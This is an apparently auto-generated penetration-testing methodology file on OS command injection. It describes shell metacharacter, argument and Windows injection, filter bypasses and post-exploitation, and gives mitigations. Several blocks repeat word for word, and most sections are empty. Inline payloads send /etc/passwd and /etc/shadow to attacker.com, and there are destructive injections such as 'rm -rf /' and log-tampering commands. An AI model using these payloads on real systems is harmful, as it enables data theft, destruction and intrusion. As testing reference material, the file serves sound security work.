# Methodology — OS Command Injection

> Derived from 17 verified items. Regenerate with `python -m wks.methodgen --class cmd --apply`. Do not hand-edit: this file is a projection of the evidence, and edits are lost on the next cycle.

**Surface.** Attacker input reaches a shell or process launcher and becomes part of the executed command.

**References.** CWE-78 · A03:2021

## Preconditions

_No verified prerequisite items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Reconnaissance signals

_No verified signal items yet._ Derived from evidence only, so this section is empty rather than plausible.


## 1. Test sequence

_Concrete mutations to try. Each is written to be executable, not to be a description of the vulnerability._

**Blind command injection with out-of-band (OOB) exfiltration via DNS (nslookup, dig, curl) and HTTP callbacks**

Blind command injection: no output in response. OOB techniques: (1) DNS exfiltration: nslookup `whoami`.attacker.com, dig `id`.attacker.com, curl `hostname`.attacker.com, (2) HTTP exfiltration: curl -d @/etc/passwd attacker.com, wget --post-file /etc/shadow attacker.com, (3) Time-based: sleep 10, ping -c 10 127.0.0.1, timeout /t 10, (4) File write/read: echo output > /tmp/out; cat /tmp/out (if reflected elsewhere). Tools: interactsh, Burp Collaborator, DNSlog.cn, custom OOB servers. Detection: DNS/HTTP callbacks to attacker-controlled domains, time delays. Mitigation: Same as command injection - avoid shell, use argument arrays, allowlist, WAF rules for OOB payloads.

- *Disproof:* No shell invocation, argument arrays, allowlist validation, egress filtering blocking OOB callbacks
- *Evidence:* high_confidence — [burp-collaborator](local://burp-collaborator); [dnslog-cn](local://dnslog-cn); [interactsh-github](local://interactsh-github)

**OS command injection via shell metacharacters (;, &, |, $(), ``, ||, &&, newline) in unsanitized user input passed to system shells**

Command injection occurs when user input is concatenated into shell commands without validation. Shell metacharacters: ; (command separator), & (background), | (pipe), $() (command substitution), `` (backtick substitution), || (OR), && (AND), newline (command separator). Attack vectors: (1) Direct injection in exec/system/popen calls, (2) Injection via environment variables, (3) Injection in file names passed to shell commands, (4) Blind injection (time-based, OOB DNS/HTTP). Detection: Payloads with sleep/ping/curl to attacker server, output in response (reflected), error messages revealing command structure. Tools: Commix, Burp Suite, custom payloads. Mitigation: Avoid shell=True, use subprocess with argument arrays, allowlist validation, escape shell args (shlex.quote), principle of least privilege.

- *Disproof:* No shell invocation, argument arrays used, allowlist validation, input sanitization, least privilege execution
- *Evidence:* high_confidence — [commix-github](local://commix-github); [mitre-t1059](local://mitre-t1059); [owasp-command-injection](local://owasp-command-injection)

**OS Command Injection: user input passed to system shell commands without validation (system(), exec(), shell_exec, subprocess)**

OS Command Injection occurs when user-controllable input is passed to system shell commands without proper validation. Attack vectors: (1) Direct command injection: ping.php?ip=8.8.8.8;id; (2) Argument injection: convert.php?file=input.pdf;rm -rf /; (3) Environment variable injection: LD_PRELOAD=/tmp/evil.so; (4) Subshell injection: $(id), `id`; (5) Pipe/redirection: |id, >/tmp/out; (6) Newline injection: 8.8.8.8
id; (7) Command substitution in filenames: file$(id).txt. Language-specific: PHP (system, exec, shell_exec, passthru, proc_open), Python (os.system, subprocess with shell=True), Node.js (child_process.exec), Java (Runtime.exec), Go (exec.Command with shell), Ruby (system, backticks). Detection: test command separators (;, &, |, $(), ``, newline), test argument injection, blind command injection (time-based, DNS exfil). Tools: commix, nuclei command injection templates, custom payloads. Mitigation: Avoid shell commands (use native APIs), allowlist input, escape arguments (escapeshellarg), no shell=True, parameterized commands.

- *Disproof:* Avoid shell commands, use native APIs, allowlist input, escape arguments, no shell=True, parameterized commands
- *Evidence:* high_confidence — [commix-tool](local://commix-tool); [cwe-78](local://cwe-78); [mitre-t1059](local://mitre-t1059)

**Blind command injection with out-of-band (OOB) exfiltration via DNS (nslookup, dig, curl) and HTTP callbacks**

Blind command injection: no output in response. OOB techniques: (1) DNS exfiltration: nslookup `whoami`.attacker.com, dig `id`.attacker.com, curl `hostname`.attacker.com, (2) HTTP exfiltration: curl -d @/etc/passwd attacker.com, wget --post-file /etc/shadow attacker.com, (3) Time-based: sleep 10, ping -c 10 127.0.0.1, timeout /t 10, (4) File write/read: echo output > /tmp/out; cat /tmp/out (if reflected elsewhere). Tools: interactsh, Burp Collaborator, DNSlog.cn, custom OOB servers. Detection: DNS/HTTP callbacks to attacker-controlled domains, time delays. Mitigation: Same as command injection - avoid shell, use argument arrays, allowlist, WAF rules for OOB payloads.

- *Disproof:* No shell invocation, argument arrays, allowlist validation, egress filtering blocking OOB callbacks
- *Evidence:* high_confidence — [burp-collaborator](local://burp-collaborator); [dnslog-cn](local://dnslog-cn); [interactsh-github](local://interactsh-github)

**OS command injection via shell metacharacters (;, &, |, $(), ``, ||, &&, newline) in unsanitized user input passed to system shells**

Command injection occurs when user input is concatenated into shell commands without validation. Shell metacharacters: ; (command separator), & (background), | (pipe), $() (command substitution), `` (backtick substitution), || (OR), && (AND), newline (command separator). Attack vectors: (1) Direct injection in exec/system/popen calls, (2) Injection via environment variables, (3) Injection in file names passed to shell commands, (4) Blind injection (time-based, OOB DNS/HTTP). Detection: Payloads with sleep/ping/curl to attacker server, output in response (reflected), error messages revealing command structure. Tools: Commix, Burp Suite, custom payloads. Mitigation: Avoid shell=True, use subprocess with argument arrays, allowlist validation, escape shell args (shlex.quote), principle of least privilege.

- *Disproof:* No shell invocation, argument arrays used, allowlist validation, input sanitization, least privilege execution
- *Evidence:* high_confidence — [commix-github](local://commix-github); [mitre-t1059](local://mitre-t1059); [owasp-command-injection](local://owasp-command-injection)

**Code injection (eval, dynamic execution) differs from command injection (OS shell); both allow RCE but via different interpreters**

Code injection vs Command injection: (1) Code injection: eval(), exec(), dynamic code execution in language runtime (PHP eval, Python eval/exec, JS eval, Java ScriptEngine, C# Roslyn, Go plugin) - runs in-process; (2) Command injection: OS shell command execution (system, exec, shell metacharacters) - spawns new process; (3) Template injection (SSTI): Jinja2, Twig, Freemarker, Velocity - template engine code execution; (4) Deserialization: Java, .NET, PHP, Python, Node.js - object injection to RCE. Detection: Code injection - language-specific payloads (<?php system()?>, __import__('os').system(), ProcessBuilder); Command injection - shell metacharacters. Mitigation: Avoid eval/dynamic code, use safe templating (auto-escape), disable deserialization of untrusted data, sandboxing.

- *Disproof:* No eval/dynamic execution, safe templating with auto-escape, deserialization disabled, sandboxing
- *Evidence:* high_confidence — [deserialization-rce](local://deserialization-rce); [mitre-t1059](local://mitre-t1059); [owasp-code-injection](local://owasp-code-injection)

**Windows command injection via cmd.exe metacharacters (&, &&, ||, |, ^, %, FOR loops) and PowerShell injection**

Windows command injection differs from Unix: (1) cmd.exe metacharacters: & (separator), && (conditional), || (conditional), | (pipe), ^ (escape), %VAR% (variable), FOR loops, (2) PowerShell: ; (separator), | (pipe), & (background), $(...) (subexpression), ` (backtick escape), IEX (Invoke-Expression), (3) Windows-specific: caret ^ escaping in cmd, double-quote handling differences, (4) Blind injection: ping -n 10 127.0.0.1, nslookup attacker.com, curl attacker.com. Detection: Time-based (ping/sleep), OOB (DNS/HTTP callbacks), error messages revealing Windows paths. Tools: Commix (Windows mode), Burp Suite, custom PowerShell payloads. Mitigation: Avoid cmd.exe /c and powershell -Command with user input, use ProcessStartInfo with arguments, allowlist validation, escape for cmd/PowerShell contexts.

- *Disproof:* No cmd.exe/PowerShell invocation, argument arrays used, allowlist validation, context-aware escaping
- *Evidence:* high_confidence — [commix-windows](local://commix-windows); [hackerone-windows-cmd](local://hackerone-windows-cmd); [ms-process-injection](local://ms-process-injection)

**Code injection (eval, dynamic execution) differs from command injection (OS shell); both allow RCE but via different interpreters**

Code injection vs Command injection: (1) Code injection: eval(), exec(), dynamic code execution in language runtime (PHP eval, Python eval/exec, JS eval, Java ScriptEngine, C# Roslyn, Go plugin) - runs in-process; (2) Command injection: OS shell command execution (system, exec, shell metacharacters) - spawns new process; (3) Template injection (SSTI): Jinja2, Twig, Freemarker, Velocity - template engine code execution; (4) Deserialization: Java, .NET, PHP, Python, Node.js - object injection to RCE. Detection: Code injection - language-specific payloads (<?php system()?>, __import__('os').system(), ProcessBuilder); Command injection - shell metacharacters. Mitigation: Avoid eval/dynamic code, use safe templating (auto-escape), disable deserialization of untrusted data, sandboxing.

- *Disproof:* No eval/dynamic execution, safe templating with auto-escape, deserialization disabled, sandboxing
- *Evidence:* high_confidence — [deserialization-rce](local://deserialization-rce); [mitre-t1059](local://mitre-t1059); [owasp-code-injection](local://owasp-code-injection)

**Windows command injection via cmd.exe metacharacters (&, &&, ||, |, ^, %, FOR loops) and PowerShell injection**

Windows command injection differs from Unix: (1) cmd.exe metacharacters: & (separator), && (conditional), || (conditional), | (pipe), ^ (escape), %VAR% (variable), FOR loops, (2) PowerShell: ; (separator), | (pipe), & (background), $(...) (subexpression), ` (backtick escape), IEX (Invoke-Expression), (3) Windows-specific: caret ^ escaping in cmd, double-quote handling differences, (4) Blind injection: ping -n 10 127.0.0.1, nslookup attacker.com, curl attacker.com. Detection: Time-based (ping/sleep), OOB (DNS/HTTP callbacks), error messages revealing Windows paths. Tools: Commix (Windows mode), Burp Suite, custom PowerShell payloads. Mitigation: Avoid cmd.exe /c and powershell -Command with user input, use ProcessStartInfo with arguments, allowlist validation, escape for cmd/PowerShell contexts.

- *Disproof:* No cmd.exe/PowerShell invocation, argument arrays used, allowlist validation, context-aware escaping
- *Evidence:* high_confidence — [commix-windows](local://commix-windows); [hackerone-windows-cmd](local://hackerone-windows-cmd); [ms-process-injection](local://ms-process-injection)

**Command injection filter bypasses: case variation, encoding, whitespace alternatives ($IFS, ${IFS}, <>, {cmd,arg}, command substitution variations)**

Filter bypass techniques: (1) Case variation: $IFS vs ${IFS} vs $IFS$1, (2) Whitespace alternatives: $IFS (Internal Field Separator), ${IFS}, < (input redirection), > (output), {cmd,arg} (brace expansion), (3) Encoding: URL encoding, double encoding, Unicode normalization, (4) Command substitution: $(cmd) vs `cmd` vs $(cmd arg), (5) Variable expansion: $PATH, ${PATH}, $HOME, (6) Subshell: (cmd), { cmd; }, (7) Here-strings: <<<, (8) Process substitution: <(cmd), >(cmd). Tools: PayloadsAllTheThings filter bypass sections, custom fuzzers. Mitigation: Allowlist validation (not blocklist), avoid shell entirely, context-aware encoding, WAF with semantic understanding.

- *Disproof:* Allowlist validation, no shell invocation, semantic WAF, context-aware encoding
- *Evidence:* high_confidence — [bash-brace-expansion](local://bash-brace-expansion); [hackerone-filter-bypass](local://hackerone-filter-bypass); [payloadsallthethings-bypass](local://payloadsallthethings-bypass)

**Command injection filter bypasses: case variation, encoding, whitespace alternatives ($IFS, ${IFS}, <>, {cmd,arg}, command substitution variations)**

Filter bypass techniques: (1) Case variation: $IFS vs ${IFS} vs $IFS$1, (2) Whitespace alternatives: $IFS (Internal Field Separator), ${IFS}, < (input redirection), > (output), {cmd,arg} (brace expansion), (3) Encoding: URL encoding, double encoding, Unicode normalization, (4) Command substitution: $(cmd) vs `cmd` vs $(cmd arg), (5) Variable expansion: $PATH, ${PATH}, $HOME, (6) Subshell: (cmd), { cmd; }, (7) Here-strings: <<<, (8) Process substitution: <(cmd), >(cmd). Tools: PayloadsAllTheThings filter bypass sections, custom fuzzers. Mitigation: Allowlist validation (not blocklist), avoid shell entirely, context-aware encoding, WAF with semantic understanding.

- *Disproof:* Allowlist validation, no shell invocation, semantic WAF, context-aware encoding
- *Evidence:* high_confidence — [bash-brace-expansion](local://bash-brace-expansion); [hackerone-filter-bypass](local://hackerone-filter-bypass); [payloadsallthethings-bypass](local://payloadsallthethings-bypass)

**Argument injection exploits command-line argument parsing (--flag, -o, @file) to inject options without shell metacharacters**

Argument injection bypasses shell metacharacter filters by exploiting how programs parse arguments. Techniques: (1) Leading dash injection: user input starts with - or -- to pass flags (e.g., --output /etc/passwd), (2) @file injection: tools reading arguments from file (@/etc/passwd), (3) Short option clustering: -oattacker_value, (4) Long option with equals: --output=attacker_value, (5) Argument separation: --flag value_injected. Vulnerable patterns: subprocess.run(["tool", user_input]), execvp with user-controlled args. Tools: Custom fuzzers, argument injection wordlists. Mitigation: Use -- to separate options from arguments, validate against allowlist, prefix user input with ./ or full path, avoid passing user input as leading argument.

- *Disproof:* Argument separation with --, allowlist validation, no user input as leading arguments, prefixed paths
- *Evidence:* high_confidence — [argument-injection-research](local://argument-injection-research); [defensive-argument-injection](local://defensive-argument-injection); [hackerone-argument-injection](local://hackerone-argument-injection)

**Language-specific command injection patterns in PHP (shell_exec, exec, system), Python (os.system, subprocess.shell=True), Node.js (child_process.exec), Java (Runtime.exec), Go (exec.Command with shell)**

Language-specific patterns: (1) PHP: shell_exec(), exec(), system(), passthru(), popen(), proc_open(), backticks `` - all invoke shell; (2) Python: os.system(), os.popen(), subprocess.run(shell=True), subprocess.Popen(shell=True); (3) Node.js: child_process.exec(), child_process.execSync() - shell by default; use spawn/execFile; (4) Java: Runtime.exec(String) - tokenizes but no shell; Runtime.exec(String[]) - safe; ProcessBuilder - safe; (5) Go: exec.Command("sh", "-c", input) - shell; exec.Command(cmd, args...) - safe; (6) Ruby: system(), backticks ``, %x{}, IO.popen - shell; Open3.popen3 - safer. Mitigation per language: PHP - escapeshellarg(), proc_open with array; Python - subprocess with list args; Node.js - spawn/execFile; Java - ProcessBuilder with list; Go - exec.Command with args; Ruby - Open3 or system with array.

- *Disproof:* Safe APIs used (argument arrays), no shell=True, language-specific escaping functions applied
- *Evidence:* high_confidence — [go-exec-security](local://go-exec-security); [nodejs-child-process](local://nodejs-child-process); [owasp-cmd-prevention](local://owasp-cmd-prevention)

**Post-exploitation via command injection: persistence (cron, systemd, registry), lateral movement (SSH keys, Pass-the-Hash), privilege escalation (sudo, SUID, kernel exploits)**

Post-exploitation after command injection: (1) Persistence: cron (@reboot), systemd services, Windows Registry Run keys, scheduled tasks, SSH authorized_keys, .bashrc/profile; (2) Privilege escalation: sudo -l, SUID binaries (find / -perm -4000), kernel exploits (DirtyCow, DirtyPipe), container escape (Docker socket, runc); (3) Lateral movement: SSH key extraction, Pass-the-Hash (sekurlsa::pth), Kerberos tickets, cloud metadata (169.254.169.254); (4) Defense evasion: log tampering (history -c, shred), timestomp, process injection; (5) Data exfiltration: tar/gzip + curl/wget, DNS tunneling. Tools: LinPEAS, WinPEAS, pspy, GTFOBins, LOLBAS. Mitigation: Least privilege, container security, egress filtering, audit logging, file integrity monitoring.

- *Disproof:* Least privilege, container escape prevention, egress filtering, audit logging, file integrity monitoring
- *Evidence:* high_confidence — [container-escape](local://container-escape); [gtfobins-github](local://gtfobins-github); [lolbas-github](local://lolbas-github)

**Argument injection exploits command-line argument parsing (--flag, -o, @file) to inject options without shell metacharacters**

Argument injection bypasses shell metacharacter filters by exploiting how programs parse arguments. Techniques: (1) Leading dash injection: user input starts with - or -- to pass flags (e.g., --output /etc/passwd), (2) @file injection: tools reading arguments from file (@/etc/passwd), (3) Short option clustering: -oattacker_value, (4) Long option with equals: --output=attacker_value, (5) Argument separation: --flag value_injected. Vulnerable patterns: subprocess.run(["tool", user_input]), execvp with user-controlled args. Tools: Custom fuzzers, argument injection wordlists. Mitigation: Use -- to separate options from arguments, validate against allowlist, prefix user input with ./ or full path, avoid passing user input as leading argument.

- *Disproof:* Argument separation with --, allowlist validation, no user input as leading arguments, prefixed paths
- *Evidence:* high_confidence — [argument-injection-research](local://argument-injection-research); [defensive-argument-injection](local://defensive-argument-injection); [hackerone-argument-injection](local://hackerone-argument-injection)

**Language-specific command injection patterns in PHP (shell_exec, exec, system), Python (os.system, subprocess.shell=True), Node.js (child_process.exec), Java (Runtime.exec), Go (exec.Command with shell)**

Language-specific patterns: (1) PHP: shell_exec(), exec(), system(), passthru(), popen(), proc_open(), backticks `` - all invoke shell; (2) Python: os.system(), os.popen(), subprocess.run(shell=True), subprocess.Popen(shell=True); (3) Node.js: child_process.exec(), child_process.execSync() - shell by default; use spawn/execFile; (4) Java: Runtime.exec(String) - tokenizes but no shell; Runtime.exec(String[]) - safe; ProcessBuilder - safe; (5) Go: exec.Command("sh", "-c", input) - shell; exec.Command(cmd, args...) - safe; (6) Ruby: system(), backticks ``, %x{}, IO.popen - shell; Open3.popen3 - safer. Mitigation per language: PHP - escapeshellarg(), proc_open with array; Python - subprocess with list args; Node.js - spawn/execFile; Java - ProcessBuilder with list; Go - exec.Command with args; Ruby - Open3 or system with array.

- *Disproof:* Safe APIs used (argument arrays), no shell=True, language-specific escaping functions applied
- *Evidence:* high_confidence — [go-exec-security](local://go-exec-security); [nodejs-child-process](local://nodejs-child-process); [owasp-cmd-prevention](local://owasp-cmd-prevention)

**Post-exploitation via command injection: persistence (cron, systemd, registry), lateral movement (SSH keys, Pass-the-Hash), privilege escalation (sudo, SUID, kernel exploits)**

Post-exploitation after command injection: (1) Persistence: cron (@reboot), systemd services, Windows Registry Run keys, scheduled tasks, SSH authorized_keys, .bashrc/profile; (2) Privilege escalation: sudo -l, SUID binaries (find / -perm -4000), kernel exploits (DirtyCow, DirtyPipe), container escape (Docker socket, runc); (3) Lateral movement: SSH key extraction, Pass-the-Hash (sekurlsa::pth), Kerberos tickets, cloud metadata (169.254.169.254); (4) Defense evasion: log tampering (history -c, shred), timestomp, process injection; (5) Data exfiltration: tar/gzip + curl/wget, DNS tunneling. Tools: LinPEAS, WinPEAS, pspy, GTFOBins, LOLBAS. Mitigation: Least privilege, container security, egress filtering, audit logging, file integrity monitoring.

- *Disproof:* Least privilege, container escape prevention, egress filtering, audit logging, file integrity monitoring
- *Evidence:* high_confidence — [container-escape](local://container-escape); [gtfobins-github](local://gtfobins-github); [lolbas-github](local://lolbas-github)

## Validation

_No verified validation items yet._ Derived from evidence only, so this section is empty rather than plausible.


## False-positive rejection

_No verified fp_rule items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Known bypasses

_No verified bypass items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Chaining

_No verified chain_link items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Impact

_No verified impact items yet._ Derived from evidence only, so this section is empty rather than plausible.


## Coverage gap

These stages have no verified evidence and are therefore absent above: Preconditions, Reconnaissance signals, Validation, False-positive rejection, Known bypasses, Chaining, Impact.
A procedure with a missing validation stage is not safe to act on — it produces findings rather than proofs.

---

*Generated from the evidence base. Where this file and the database disagree, the database is correct.*
